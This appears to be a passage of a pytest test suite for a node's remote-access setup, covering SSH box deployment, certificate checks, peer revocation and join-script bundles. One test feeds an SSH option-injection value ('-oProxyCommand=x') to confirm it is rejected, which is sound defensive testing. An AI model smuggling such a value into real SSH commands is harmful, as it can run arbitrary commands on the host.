        ({"arch": "amd64", "root": "yes", "packages": "apt", "host_key": ""}, "ed25519 host key"),
    ],
)
def test_setup_stops_before_changing_anything_when_the_box_will_not_do(
    seams, monkeypatch, capsys, facts, reason
):
    monkeypatch.setattr(RemoteBox, "probe", classmethod(lambda cls, d, ssh_to=None: facts))
    assert RemoteAccess.setup(BOX, yes=True) == 1
    assert reason in capsys.readouterr().out and seams == []


def test_a_box_under_another_name_needs_a_new_ca(seams, monkeypatch, capsys):
    RemoteSettings.write({"dns_name": "old.example.org", "overlay_name": "x"})
    RemoteCertificateAuthority.ca_certificate().parent.mkdir(parents=True, exist_ok=True)
    RemoteCertificateAuthority.ca_certificate().write_text("ca", encoding="utf-8")
    monkeypatch.setattr(RemoteCertificateAuthority, "permits", classmethod(lambda cls, d: False))
    assert RemoteAccess.setup(BOX, yes=True) == 1
    assert "remove --purge" in capsys.readouterr().out and seams == []


def test_a_box_under_another_name_with_no_ca_yet_goes_ahead(seams, monkeypatch):
    RemoteSettings.write({"dns_name": "old.example.org", "overlay_name": "x"})
    monkeypatch.setattr(RemoteCertificateAuthority, "permits", classmethod(lambda cls, d: False))
    assert RemoteAccess.setup(BOX, yes=True) == 0 and seams[1][0] == "ca"


def test_declining_changes_nothing(seams, monkeypatch):
    monkeypatch.setattr(RemoteAccess, "_confirm", classmethod(lambda cls, q: False))
    assert RemoteAccess.setup(BOX) == 1 and seams == []


def test_remote_access_setup_box_only_refuses_when_the_tunnel_key_cannot_be_made(
    seams, monkeypatch, capsys
):
    monkeypatch.setattr(RemoteTunnel, "public_key", classmethod(lambda cls: None))
    assert RemoteAccess.setup(BOX, yes=True, ssh_to="my-box", box_only=True) == 1
    assert ("deploy", BOX, "amd64", "my-box") not in seams
    assert "ssh-keygen could not make the tunnel's key" in capsys.readouterr().out


def test_remote_access_setup_box_only_refuses_when_the_box_will_not_deploy(seams, monkeypatch):
    monkeypatch.setattr(RemoteBox, "deploy", classmethod(lambda cls, *a, ssh_to=None: False))
    assert RemoteAccess.setup(BOX, yes=True, ssh_to="my-box", box_only=True) == 1
    assert RemoteSettings.read() is None
    assert not RemoteTunnel.known_hosts().exists()


def test_box_only_deploys_the_box_and_runs_nothing_on_the_node(seams, capsys):
    assert RemoteAccess.setup(BOX, yes=True, ssh_to="my-box", box_only=True) == 0
    steps = [entry[0] for entry in seams]
    assert steps == ["probe", "ca", "issue", "issue", "deploy"], (
        "no container, no tunnel, no key minted, no join, no advert"
    )
    assert ("probe", BOX, "my-box") in seams and ("deploy", BOX, "amd64", "my-box") in seams
    record = RemoteSettings.read()
    assert record["box_only"] is True and record["ssh"] == "my-box" and "node_peer" not in record
    assert (
        RemoteTunnel.known_hosts().read_text(encoding="utf-8").startswith(BOX + " ssh-ed25519 ")
    ), "the tunnel pins the box by its DNS name"
    assert RemoteSettings.read_private("admin-token") is None
    assert f"ragon-admin remote setup {BOX} --ssh my-box" in capsys.readouterr().out


def test_setup_after_box_only_finishes_with_the_remembered_alias(seams):
    assert RemoteAccess.setup(BOX, yes=True, ssh_to="my-box", box_only=True) == 0
    seams.clear()
    assert RemoteAccess.setup(BOX, yes=True) == 0
    assert (
        ("probe", BOX, "my-box") in seams and ("tunnel", BOX) in seams and ("start", False) in seams
    )
    record = RemoteSettings.read()
    assert record["node_peer"] is True and record["ssh"] == "my-box" and "box_only" not in record


def test_box_only_on_a_finished_setup_keeps_its_record(seams):
    assert RemoteAccess.setup(BOX, yes=True) == 0
    seams.clear()
    assert RemoteAccess.setup(BOX, yes=True, box_only=True) == 0
    assert [entry[0] for entry in seams] == ["probe", "ca", "issue", "issue", "deploy"]
    record = RemoteSettings.read()
    assert record["node_peer"] is True and "box_only" not in record


def test_box_only_under_another_name_records_the_new_box(seams, monkeypatch, capsys):
    """The finished record was kept whole, so it went on naming the old box."""
    assert RemoteAccess.setup(BOX, yes=True) == 0
    monkeypatch.setattr(RemoteCertificateAuthority, "permits", classmethod(lambda cls, d: True))
    other = "relay2.example.org"
    capsys.readouterr()
    assert RemoteAccess.setup(other, yes=True, box_only=True) == 0
    record = RemoteSettings.read()
    assert record["dns_name"] == other and record["box_only"] is True
    assert f"ragon-admin remote setup {other}" in capsys.readouterr().out


@pytest.mark.parametrize(
    "destination", ["192.0.2.7", "root@192.0.2.7", "[2001:db8::1]", "two words", "-oProxyCommand=x"]
)
def test_the_ssh_destination_is_never_an_address(seams, destination, capsys):
    assert RemoteAccess.setup(BOX, yes=True, ssh_to=destination) == 2
    assert seams == [] and RemoteSettings.read() is None


def test_an_alias_reaches_ssh_but_the_box_keeps_its_dns_name(monkeypatch):
    calls = []
    monkeypatch.setattr(
        RemoteBox,
        "_run",
        classmethod(
            lambda cls, argv, input_bytes=None, timeout=600: (
                calls.append(argv) or _done(argv, "active\nactive\n")
            )
        ),
    )
    assert RemoteBox.unit_states(BOX, ssh_to="my-box") == {"haproxy": "active", "relay": "active"}
    assert RemoteBox.remove(BOX, ssh_to="my-box") is False
    assert [argv[-2] for argv in calls] == ["my-box", "my-box"]
    assert RemoteBox.unit_states(BOX) is not None and calls[-1][-2] == BOX


@pytest.mark.parametrize(
    "own, other, healthy_words",
    [
        ("verified", "closed", "reaches this node's control plane"),
        ("closed", "closed", "the tunnel is not up"),
        ("foreign", "closed", "something other than this node"),
        ("unreachable", "unreachable", "does not take a connection"),
        ("verified", "answered", "ANOTHER NAME GOT A TLS ANSWER"),
    ],
)
def test_the_public_port_line_says_what_443_did(own, other, healthy_words):
    assert healthy_words in RemoteBox.public_port_line({"own": own, "other": other})


def test_the_public_port_is_checked_with_the_boxs_name_and_another(monkeypatch, tmp_path):
    seen = []
    monkeypatch.setattr(
        RemoteBox,
        "_handshake",
        classmethod(
            lambda cls, d, port, name, ca, timeout=10, expected=None: (
                seen.append((d, port, name, ca)) or ("verified" if ca else "closed")
            )
        ),
    )
    ca = tmp_path / "ca.crt"
    assert RemoteBox.check_public_port(BOX, ca) == {"own": "verified", "other": "closed"}
    assert seen == [(BOX, 443, BOX, ca), (BOX, 443, "not-this-box.invalid", None)]


def _one_connection_server(certificate=None, key=None):
    """A scratch loopback listener for one connection: TLS with the given certificate, or a bare close."""
    listener = socket.socket()
    listener.bind(("127.0.0.1", 0))
    listener.listen(1)

    def handshake(connection):
        context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        context.load_cert_chain(str(certificate), str(key))
        with (
            contextlib.suppress(ssl.SSLError, OSError),
            context.wrap_socket(connection, server_side=True),
        ):
            pass

    def serve():
        with listener:
            connection, _ = listener.accept()
            with connection:
                if certificate is not None:
                    handshake(connection)

    threading.Thread(target=serve, daemon=True).start()
    return listener.getsockname()[1]


@needs_openssl
def test_a_handshake_tells_the_node_from_a_stranger_and_from_nothing(tmp_path):
    RemoteCertificateAuthority.ensure(BOX)
    ca = RemoteCertificateAuthority.ca_certificate()
    node_certificate, node_key = RemoteCertificateAuthority.issue("control-plane", [BOX])
    assert (
        RemoteBox._handshake(
            "127.0.0.1", _one_connection_server(node_certificate, node_key), BOX, ca
        )
        == "verified"
    )
    stranger_certificate, stranger_key = tmp_path / "s.crt", tmp_path / "s.key"
    stranger = tmp_path / "s.cnf"
    stranger.write_text(
        "[req]\ndistinguished_name = name\nx509_extensions = leaf\n[name]\n[leaf]\n"
        f"subjectAltName = DNS:{BOX}\n",
        encoding="utf-8",
    )
    assert RemoteCertificateAuthority.make_key(stranger_key).returncode == 0
    subprocess.run(
        [
            "openssl",
            "req",
            "-x509",
            "-new",
            "-config",
            str(stranger),
            "-key",
            str(stranger_key),
            "-subj",
            f"/CN={BOX}",
            "-days",
            "1",
            "-out",
            str(stranger_certificate),
        ],
        check=True,
        capture_output=True,
    )
    assert (
        RemoteBox._handshake(
            "127.0.0.1", _one_connection_server(stranger_certificate, stranger_key), BOX, ca
        )
        == "foreign"
    )
    assert (
        RemoteBox._handshake(
            "127.0.0.1",
            _one_connection_server(stranger_certificate, stranger_key),
            "not-this-box.invalid",
            None,
        )
        == "answered"
    )
    assert RemoteBox._handshake("127.0.0.1", _one_connection_server(), BOX, ca) == "closed"
    with socket.socket() as reserved:
        reserved.bind(("127.0.0.1", 0))
        port = reserved.getsockname()[1]
        assert RemoteBox._handshake("127.0.0.1", port, BOX, ca, timeout=2) == "unreachable"


def test_status_of_a_box_only_setup_names_the_missing_half(monkeypatch, capsys):
    RemoteSettings.write(
        {
            "dns_name": BOX,
            "overlay_name": f"ragon-{NODE_ID}.netbird.selfhosted",
            "box_only": True,
            "ssh": "my-box",
        }
    )
    monkeypatch.setattr(
        RemoteBox,
        "unit_states",
        classmethod(lambda cls, d, ssh_to=None: {"haproxy": "active", "relay": "active"}),
    )
    monkeypatch.setattr(
        RemoteBox,
        "check_public_port",
        classmethod(lambda cls, d, ca: {"own": "closed", "other": "closed"}),
    )
    monkeypatch.setattr(
        RemoteTunnel, "state", classmethod(lambda cls: pytest.fail("the tunnel was asked about"))
    )
    assert RemoteAccess.status() == 1
    out = capsys.readouterr().out
    assert (
        "haproxy active, relay active" in out
        and "not set up yet (--box-only)" in out
        and "--ssh my-box" in out
    )


def test_status_is_green_only_when_443_reaches_the_node(monkeypatch, capsys):
    _set_up()
    monkeypatch.setattr(
        RemoteBox,
        "unit_states",
        classmethod(lambda cls, d, ssh_to=None: {"haproxy": "active", "relay": "active"}),
    )
    monkeypatch.setattr(RemoteTunnel, "state", classmethod(lambda cls: "active"))
    monkeypatch.setattr(RemoteControlPlane, "running", classmethod(lambda cls: True))
    monkeypatch.setattr(RemoteControlPlane, "peers", classmethod(lambda cls, d, t: PEERS))
    port = {"own": "verified", "other": "closed"}
    monkeypatch.setattr(RemoteBox, "check_public_port", classmethod(lambda cls, d, ca: dict(port)))
    assert RemoteAccess.status() == 0
    port["own"] = "closed"
    assert RemoteAccess.status() == 1


def _set_up():
    RemoteSettings.write(
        {
            "dns_name": BOX,
            "overlay_name": f"ragon-{NODE_ID}.netbird.selfhosted",
            "overlay_domain": "netbird.selfhosted",
            "node_peer": True,
        }
    )
    RemoteSettings.write_private("admin-token", "tok")


PEERS = [
    {
        "id": "p0",
        "name": f"ragon-{NODE_ID}",
        "dns_label": f"ragon-{NODE_ID}.netbird.selfhosted",
        "connected": True,
    },
    {
        "id": "p1",
        "name": "laptop",
        "dns_label": "laptop.netbird.selfhosted",
        "connected": True,
        "os": "Ubuntu",
    },
    {
        "id": "p2",
        "name": "laptop-2",
        "dns_label": "laptop-2.netbird.selfhosted",
        "connected": False,
        "last_seen": "t",
    },
]


def test_revoke_deletes_exactly_one_peer(monkeypatch):
    _set_up()
    deleted = []
    monkeypatch.setattr(RemoteControlPlane, "peers", classmethod(lambda cls, d, t: PEERS))
    monkeypatch.setattr(
        RemoteControlPlane,
        "delete_peer",
        classmethod(lambda cls, d, t, p: deleted.append(p) or True),
    )
    assert RemoteAccess.revoke("laptop") == 0 and deleted == ["p1"], (
        "an exact name wins over a prefix"
    )
    assert RemoteAccess.revoke("lap") == 1 and deleted == ["p1"], (
        "an ambiguous prefix deletes nothing"
    )
    assert RemoteAccess.revoke("ragon-") == 1 and deleted == ["p1"], (
        "the node itself is not revoked"
    )


ODD_PEERS = [
    {"id": "k", "name": "Kitchen", "dns_label": "kpc.netbird.selfhosted"},
    {"id": "t", "name": "Office", "dns_label": "tv.netbird.selfhosted"},
    {"id": "o", "name": "tv.netbird.selfhosted (old)", "dns_label": "old.netbird.selfhosted"},
]


@pytest.mark.parametrize(
    "name, deleted",
    [
        ("kit", "k"),  # a prefix of the name alone
        ("KPC", "k"),  # a prefix of the overlay name alone, in any case
        (" Kitchen ", "k"),
        ("tv.netbird.selfhosted", "t"),  # the exact overlay name wins over a prefix of a name
    ],
)
def test_revoke_matches_a_name_or_an_overlay_name_by_prefix_in_any_case(monkeypatch, name, deleted):
    _set_up()
    gone = []
    monkeypatch.setattr(RemoteControlPlane, "peers", classmethod(lambda cls, d, t: ODD_PEERS))
    monkeypatch.setattr(
        RemoteControlPlane, "delete_peer", classmethod(lambda cls, d, t, p: gone.append(p) or True)
    )
    assert RemoteAccess.revoke(name) == 0 and gone == [deleted]


def test_revoke_knows_the_node_by_its_overlay_name_and_needs_one_to_refuse(monkeypatch):
    _set_up()
    gone = []
    own = f"ragon-{NODE_ID}.netbird.selfhosted"
    peers = [{"id": "n", "name": "node", "dns_label": own + "."}, *ODD_PEERS]
    monkeypatch.setattr(RemoteControlPlane, "peers", classmethod(lambda cls, d, t: peers))
    monkeypatch.setattr(
        RemoteControlPlane, "delete_peer", classmethod(lambda cls, d, t, p: gone.append(p) or True)
    )
    assert RemoteAccess.revoke("node") == 1 and gone == [], "the root dot does not hide the node"
    RemoteSettings.write({"dns_name": BOX})
    assert RemoteAccess.revoke("kitchen") == 0 and gone == ["k"], (
        "a record with no overlay name refuses nothing"
    )


def test_remove_keeps_the_ca_and_purge_deletes_everything(monkeypatch):
    _set_up()
    calls = []
    monkeypatch.setattr(
        RemoteAccess, "_advertise", classmethod(lambda cls, name: calls.append(("advertise", name)))
    )
    monkeypatch.setattr(
        RemoteBox,
        "remove",
        classmethod(lambda cls, d, ssh_to=None: calls.append(("box", d)) or True),
    )
    monkeypatch.setattr(RemoteTunnel, "remove", classmethod(lambda cls: calls.append(("tunnel",))))
    monkeypatch.setattr(
        RemoteControlPlane, "stop", classmethod(lambda cls: calls.append(("stop",)) or True)
    )
    monkeypatch.setattr(
        RemoteNodePeer, "leave", classmethod(lambda cls, yes: calls.append(("leave",)) or True)
    )
    monkeypatch.setattr(
        RemoteControlPlane, "remove_proxy", classmethod(lambda cls: calls.append(("proxy",)))
    )
    monkeypatch.setattr(
        RemotePublicCertificate, "remove_timer", classmethod(lambda cls: calls.append(("timer",)))
    )
    assert RemoteAccess.remove(yes=True) == 0
    assert calls == [("box", BOX), ("tunnel",)] and RemoteSettings.read() is not None
    calls.clear()
    assert RemoteAccess.remove(purge=True, yes=True) == 0
    assert calls == [
        ("box", BOX),
        ("tunnel",),
        ("stop",),
        ("proxy",),
        ("timer",),
        ("leave",),
        ("advertise", None),
    ]
    left = [path.name for path in RemoteSettings.folder().rglob("*")]
    assert left in ([], ["hooks.lock"]), "the lock's file may stay: another command may wait for it"


def test_a_bundle_carries_names_the_ca_and_a_fresh_key(monkeypatch):
    _set_up()
    RemoteCertificateAuthority.ca_certificate().parent.mkdir(parents=True, exist_ok=True)
    RemoteCertificateAuthority.ca_certificate().write_text(
        "-----BEGIN CERTIFICATE-----\n", encoding="utf-8"
    )
    monkeypatch.setattr(
        RemoteControlPlane,
        "setup_key",
        classmethod(lambda cls, d, t, n, ephemeral=False: f"KEY for {n}"),
    )
    tls = ModelGateTls.directory()
    tls.mkdir(parents=True, exist_ok=True)
    (tls / CA_CERT).write_text("gate certificate", encoding="utf-8")
    (tls / "web-ca.pem").write_text("web certificate", encoding="utf-8")
    bundle = RemoteAccess.bundle(RemoteSettings.read(), "tok", NODE_ID, "laptop")
    assert (bundle["gate_ca"], bundle["web_ca"]) == ("gate certificate", "web certificate")
    assert bundle["matrix_ca"] == "" and bundle["matrix_ca_fingerprint"] == ""
    assert bundle["setup_key"] == "KEY for client laptop" and bundle["node"] == NODE_ID
    assert bundle["management_url"] == "https://relay.example.org:443"
    assert bundle["relay"] == "rels://relay.example.org:33080"
    assert bundle["overlay_name"] == f"ragon-{NODE_ID}.netbird.selfhosted" and bundle[
        "ca"
    ].startswith("-----BEGIN")


def _bundle_file_ready(monkeypatch):
    _set_up()
    RemoteCertificateAuthority.ca_certificate().parent.mkdir(parents=True, exist_ok=True)
    RemoteCertificateAuthority.ca_certificate().write_text(
        "-----BEGIN CERTIFICATE-----\n", encoding="utf-8"
    )
    monkeypatch.setattr(RemoteAccess, "_node_id", classmethod(lambda cls: NODE_ID))
    minted = []

    def setup_key(cls, dns_name, token, name, ephemeral=False, minutes=10):
        minted.append((name, ephemeral) if minutes == 10 else (name, ephemeral, minutes))
        return "SECRET-KEY-1"

    monkeypatch.setattr(RemoteControlPlane, "setup_key", classmethod(setup_key))
    monkeypatch.setattr(
        RemoteEnrolment,
        "serve",
        classmethod(lambda cls, *a, **k: pytest.fail("a bundle file opens no listener")),
    )
    return minted


def test_a_bundle_file_holds_an_ephemeral_peers_bundle_in_a_private_file(
    monkeypatch, tmp_path, capsys
):
    minted = _bundle_file_ready(monkeypatch)
    target = tmp_path / "bundle.json"
    assert RemoteAccess.bundle_file(str(target)) == 0
    assert minted == [("client bundle file", True)]
    if os.name == "nt":
        from dreamference.node.service_key import is_private_path

        assert is_private_path(target)
    else:
        assert target.stat().st_mode & 0o777 == 0o600
    bundle = json.loads(target.read_text(encoding="utf-8"))
    assert bundle["setup_key"] == "SECRET-KEY-1" and bundle["node"] == NODE_ID
    assert bundle["overlay_name"] == f"ragon-{NODE_ID}.netbird.selfhosted"
    assert bundle["management_url"] == "https://relay.example.org:443"
    assert bundle["ca"].startswith("-----BEGIN")
    assert "SECRET-KEY-1" not in capsys.readouterr().out


def test_a_ttl_lifetime_is_a_number_with_a_unit_up_to_a_day():
    parse = RemoteAccess.parse_ttl
    assert [parse(t) for t in ("90m", "2h", "1d", "45")] == [90, 120, 1440, 45]
    assert [parse(t) for t in ("25h", "2d", "0m", "", "h", "2 hours", "-5m")] == [None] * 7


def test_a_ttl_bundle_is_an_ordinary_peers_key_that_waits(monkeypatch, tmp_path):
    minted = _bundle_file_ready(monkeypatch)
    target = tmp_path / "bundle.json"
    assert RemoteAccess.bundle_file(str(target), ttl="2h", name="house-1") == 0
    assert minted == [("client house-1", False, 120)]
    assert json.loads(target.read_text(encoding="utf-8"))["setup_key"] == "SECRET-KEY-1"


def test_a_ttl_over_a_day_or_a_bad_name_mints_nothing(monkeypatch, tmp_path):
    minted = _bundle_file_ready(monkeypatch)
    assert RemoteAccess.bundle_file(str(tmp_path / "a"), ttl="25h") == 1
    assert RemoteAccess.bundle_file(str(tmp_path / "b"), join=True, name="Bad Name") == 1
    assert RemoteAccess.bundle_file(str(tmp_path / "c"), name="a" * 64) == 1, "one DNS label"
    assert minted == [] and not (tmp_path / "a").exists() and not (tmp_path / "b").exists()
    assert RemoteAccess.bundle_file(str(tmp_path / "d"), name="a" * 63) == 0


def test_a_bundle_file_leaves_the_ca_out_when_the_certificate_is_public(monkeypatch, tmp_path):
    _bundle_file_ready(monkeypatch)
    RemoteSettings.write({**RemoteSettings.read(), "public_certificate": True})
    target = tmp_path / "bundle.json"
    assert RemoteAccess.bundle_file(str(target)) == 0
    assert json.loads(target.read_text(encoding="utf-8"))["ca"] == ""


def test_a_join_file_is_one_private_line_that_decodes_to_a_valid_script(
    monkeypatch, tmp_path, capsys
):
    minted = _bundle_file_ready(monkeypatch)
    target = tmp_path / "join.txt"
    assert RemoteAccess.bundle_file(str(target), join=True, name="house-1", ssh_user="owner") == 0
    assert minted == [("client house-1", False, 120)]  # two hours, one use, not ephemeral
    if os.name == "nt":
        from dreamference.node.service_key import is_private_path

        assert is_private_path(target)
    else:
        assert target.stat().st_mode & 0o777 == 0o600
    text = target.read_text(encoding="utf-8")
    assert text.count("\n") == 1 and text.startswith(" printf %s '")
    # The script reaches sudo on a pipe: never an argument sudo logs or /proc/<pid>/cmdline shows.
    assert text.rstrip("\n").endswith("| base64 -d | sudo bash -s") and "bash -c" not in text
    assert "SECRET-KEY-1" not in text  # only inside the base64
    assert "SECRET-KEY-1" not in capsys.readouterr().out
    encoded = text.split("'")[1]
    script = base64.b64decode(encoded).decode()
    assert "SECRET-KEY-1" in script and "--setup-key-file" in script
    assert "--setup-key " not in script and "set -x" not in script
    assert "BEGIN CERTIFICATE" in script  # no public certificate recorded: the CA travels
    path = tmp_path / "join.sh"
    path.write_text(script, encoding="utf-8")
    if shutil.which("bash") is not None:
        assert subprocess.run(["bash", "-n", str(path)], check=False).returncode == 0
    assert "ragon-" in script
    assert "gx10-remote" in script and "User" in script
    # One function called last, so nothing in the script can read the rest of it as its input.
    assert script.startswith("join_main() {\nset -eu\n") and script.endswith("\n}\njoin_main\n")


def test_the_join_script_leaves_out_the_ca_when_the_certificate_is_public():
    bundle = {
        "management_url": "https://remote.example.org:443",
        "setup_key": "K",
        "overlay_name": "ragon-ab.netbird.selfhosted",
        "ca": "",
    }
    script = RemoteJoinScript.script(bundle)
    assert "update-ca-certificates" not in script and "ca.crt" not in script
    for arch in ("amd64", "arm64"):  # the laptop (x86-64) and the GB10s (arm64) both have a pin
        assert CLIENT_ARCHIVES[arch] in script
    assert set(re.findall(r"@[A-Z_0-9]+@", script)) == {"@ARCH@"}  # no placeholder left unfilled
    assert "netbird_0.80.0_linux_@ARCH@.tar.gz" in script


def test_a_bundle_file_never_overwrites_and_mints_nothing_when_refused(monkeypatch, tmp_path):
    minted = _bundle_file_ready(monkeypatch)
    target = tmp_path / "bundle.json"
    target.write_text("keep", encoding="utf-8")
    assert RemoteAccess.bundle_file(str(target)) == 1
    assert RemoteAccess.bundle_file(str(tmp_path / "missing" / "bundle.json")) == 1
    assert target.read_text(encoding="utf-8") == "keep" and minted == []


def test_a_bundle_file_needs_remote_access_set_up(tmp_path, capsys):
    assert RemoteAccess.bundle_file(str(tmp_path / "bundle.json")) == 3
    assert not (tmp_path / "bundle.json").exists()
    assert "not set up" in capsys.readouterr().out


def test_status_without_setup_says_so(capsys):
    assert RemoteAccess.status() == 3 and "not set up" in capsys.readouterr().out


# -- the advertisement and the CLI ------------------------------------------------------------------


def test_the_advert_carries_the_overlay_name_only_when_set_up():
    plain = NodeServiceFile.render(port=8000, node_id=NODE_ID, version="0.9.1")
    assert "remote=" not in plain
    with_remote = NodeServiceFile.render(
        port=8000, node_id=NODE_ID, version="0.9.1", remote="ragon-x.netbird.selfhosted"
    )
    assert NodeServiceFile.parse(with_remote)["remote"] == "ragon-x.netbird.selfhosted"
    NodeServiceFile.service_path.write_text(with_remote, encoding="utf-8")
    assert NodeServiceFile.update(state="ready") is True
    assert NodeServiceFile.read()["remote"] == "ragon-x.netbird.selfhosted", (
        "a state change keeps it"
    )
    assert NodeServiceFile.update(remote=None) is True and "remote" not in NodeServiceFile.read()


def test_the_cli_has_the_remote_group():
    from dreamference.cli.dreamference_cli_controller import DreamferenceCLIController

    parser = DreamferenceCLIController.build_parser()
    args = parser.parse_args(["remote", "setup", BOX, "--yes"])
    assert args.remote_command == "setup" and args.dns_name == BOX and args.yes
    assert args.ssh_to is None and not args.box_only
    staged = parser.parse_args(["remote", "setup", BOX, "--ssh", "my-box", "--box-only"])
    assert staged.ssh_to == "my-box" and staged.box_only
    assert parser.parse_args(["remote", "remove", "--purge"]).purge
    assert parser.parse_args(["remote", "code"]).bundle_file is None
    assert (
        parser.parse_args(["remote", "code", "--bundle-file", "/x/b.json"]).bundle_file
        == "/x/b.json"
    )
    assert "remote" in parser.command_groups


def test_the_first_start_fetches_the_geolocation_databases_once_then_has_no_route_out(monkeypatch):
    # Found on the node: with no route out and no databases, the server stops at
    # "could not initialize geolocation service" and restarts forever.
    calls = []

    def run(cls, argv, timeout=300):
        calls.append(argv)
        if argv[:2] == ["docker", "run"] and "bridge" in argv:
            _geolocation_files()
        return _done(argv)

    monkeypatch.setattr(RemoteControlPlane, "_run", classmethod(run))
    assert not RemoteControlPlane.geolocation_ready()
    assert RemoteControlPlane.start(setup_pat=True)
    runs = [argv for argv in calls if argv[:2] == ["docker", "run"]]
    fetch, real = runs
    assert fetch[fetch.index("--network") + 1] == "bridge" and "--ip" not in fetch
    assert fetch[fetch.index("--restart") + 1] == "no"
    assert "-p" not in fetch and "NB_SETUP_PAT_ENABLED=true" not in fetch
    assert calls[calls.index(fetch) + 1] == ["docker", "rm", "-f", "dreamference-remote"]
    assert (
        real[real.index("--network") + 1] == "dreamference-remote"
        and "NB_SETUP_PAT_ENABLED=true" in real
    )
    assert RemoteControlPlane.geolocation_ready()


def test_no_databases_after_the_wait_is_a_failed_start(monkeypatch):
    calls = []
    monkeypatch.setattr(
        RemoteControlPlane,
        "_run",
        classmethod(lambda cls, argv, timeout=300: calls.append(argv) or _done(argv)),
    )
    monkeypatch.setattr("dreamference.remote.remote_control_plane.GEO_WAIT_S", 0.0)
    assert not RemoteControlPlane.start()
    assert sum(argv[:2] == ["docker", "run"] for argv in calls) == 1, "the real start never happens"
    assert calls[-1] == ["docker", "rm", "-f", "dreamference-remote"]


def _run_node_peer_script(tmp_path, monkeypatch, store_text: str) -> list[str]:
    """Runs the node's root script against stand-ins for every command; returns their calls."""
    if sys.platform == "win32":
        pytest.skip("remote_node_peer root script is a Linux bash script")
    import subprocess

    from dreamference.remote import remote_node_peer

    bin_dir, calls = tmp_path / "bin", tmp_path / "calls"
    bin_dir.mkdir()
    for name in ("netbird", "update-ca-certificates"):
        stub = bin_dir / name
        stub.write_text(f'#!/bin/sh\necho "{name} $*" >> {calls}\n', encoding="utf-8")
        stub.chmod(0o755)
    install = bin_dir / "install"
    install.write_text(f'#!/bin/sh\necho "install $*" >> {calls}\ncp "$3" "$4"\n', encoding="utf-8")
    install.chmod(0o755)
    ca, store = tmp_path / "ca.crt", tmp_path / "store.crt"
    ca.write_text("new CA\n", encoding="utf-8")
    store.write_text(store_text, encoding="utf-8")
    monkeypatch.setattr(remote_node_peer, "TRUST_STORE_FILE", str(store))
    script = RemoteNodePeer.script(
        None, ca, "https://remote.example.org:443", tmp_path / "key", f"ragon-{NODE_ID}"
    )
    env = {"PATH": f"{bin_dir}:/usr/bin:/bin"}
    subprocess.run(["bash", "-c", script], env=env, check=True)
    return calls.read_text(encoding="utf-8").splitlines()


def test_a_changed_ca_restarts_the_running_client_before_it_logs_in(tmp_path, monkeypatch):
    # A daemon started before the CA changed keeps the old roots (Go loads them once per
    # process): without the restart its login to the new management fails.
    calls = _run_node_peer_script(tmp_path, monkeypatch, "old CA\n")
    assert any(call.startswith("install -m 0644") for call in calls)
    stop, start = calls.index("netbird service stop"), calls.index("netbird service start")
    down = calls.index("netbird down")
    up = next(i for i, call in enumerate(calls) if call.startswith("netbird up"))
    assert stop < start < down < up


def test_an_unchanged_ca_keeps_the_client_running_but_resets_a_stale_profile(tmp_path, monkeypatch):
    # A profile from an earlier control plane made `netbird up` answer "Already connected".
    calls = _run_node_peer_script(tmp_path, monkeypatch, "new CA\n")
    assert not any(call.startswith("install") for call in calls)
    assert "netbird service stop" not in calls
    down = calls.index("netbird down")
    assert any(call.startswith("netbird up") for call in calls[down:])


# -- the public certificate (spec §15) --------------------------------------------------------------

ACCOUNT = "https://acme-v02.api.letsencrypt.org/acme/acct/123"


def _lego_archive(binary=b"#!/bin/sh\n"):
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
        info = tarfile.TarInfo("lego")
        info.size = len(binary)
        archive.addfile(info, io.BytesIO(binary))
    return buffer.getvalue()


def _token():
    path = pathlib.Path(remote_settings.CLOUDFLARE_TOKEN_FILE).expanduser()
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("cf-secret-token\n", encoding="utf-8")
    path.chmod(0o600)
    return path


def _account(staging=False, url=ACCOUNT):
    host = "acme-staging-v02.api.letsencrypt.org" if staging else "acme-v02.api.letsencrypt.org"
    path = RemotePublicCertificate.folder(staging) / "accounts" / host / "ragon-node"
    path.mkdir(parents=True, exist_ok=True)
    (path / "account.json").write_text(
        json.dumps({"registration": {"accountURL": url}}), encoding="utf-8"
    )


def test_lego_is_pinned_and_a_wrong_digest_installs_nothing(monkeypatch):
    archive = _lego_archive()
    monkeypatch.setattr("platform.machine", lambda: "aarch64")
    monkeypatch.setattr(RemotePublicCertificate, "_download", classmethod(lambda cls, url: archive))
    assert RemotePublicCertificate.lego() is None, "the digest is not the pinned one"
    monkeypatch.setitem(remote_settings.LEGO_ARCHIVES, "arm64", hashlib.sha256(archive).hexdigest())
    binary = RemotePublicCertificate.lego()
    assert binary is not None and binary.name == f"lego-{remote_settings.LEGO_VERSION}"
    if os.name == "nt":
        from dreamference.node.service_key import is_private_path

        assert binary.is_file() and is_private_path(RemotePublicCertificate.folder())
    else:
        assert oct(binary.stat().st_mode & 0o777) == "0o700"
        assert oct(RemotePublicCertificate.folder().stat().st_mode & 0o777) == "0o700"
    assert "v5.5.2" in remote_settings.LEGO_URL.format(version="5.5.2", arch="arm64")


def test_lego_gets_the_token_by_file_never_in_its_environment(monkeypatch):
    monkeypatch.setenv("CF_DNS_API_TOKEN", "leaked")
    env = RemotePublicCertificate.lego_env()
    assert "CF_DNS_API_TOKEN" not in env
    assert (
        pathlib.Path(env["CF_DNS_API_TOKEN_FILE"])
        .as_posix()
        .endswith(".config/dreamference/cloudflare-token")
    )
    argv = RemotePublicCertificate.lego_argv(pathlib.Path("/x/lego"), ["run"], staging=True)
    assert argv[:2] == [str(pathlib.Path("/x/lego")), "run"]
    assert argv[argv.index("--server") + 1] == remote_settings.ACME_STAGING
    assert pathlib.Path(argv[argv.index("--path") + 1]).as_posix().endswith("remote/acme-staging")
    assert "--accept-tos" in argv and "--email" not in argv


def test_caa_allows_only_this_account_by_dns01_and_no_wildcard():
    records = RemotePublicCertificate.caa_records([ACCOUNT])
    assert records == [
        {
            "flags": 0,
            "tag": "issue",
            "value": f"letsencrypt.org; validationmethods=dns-01; accounturi={ACCOUNT}",
        },
        {"flags": 0, "tag": "issuewild", "value": ";"},
    ]


def _fake_cloudflare(monkeypatch, existing):
    calls = []

    def call(cls, method, path, body=None):
        calls.append((method, path, body))
        if path.startswith("/zones?name=remote."):
            return 200, {"result": []}
        if path.startswith("/zones?name="):
            return 200, {"result": [{"id": "z1"}]}
        if method == "GET":
            return 200, {"result": existing, "result_info": {"total_count": len(existing)}}
        return 200, {"result": {}}

    monkeypatch.setattr(RemotePublicCertificate, "_cloudflare", classmethod(call))
    return calls


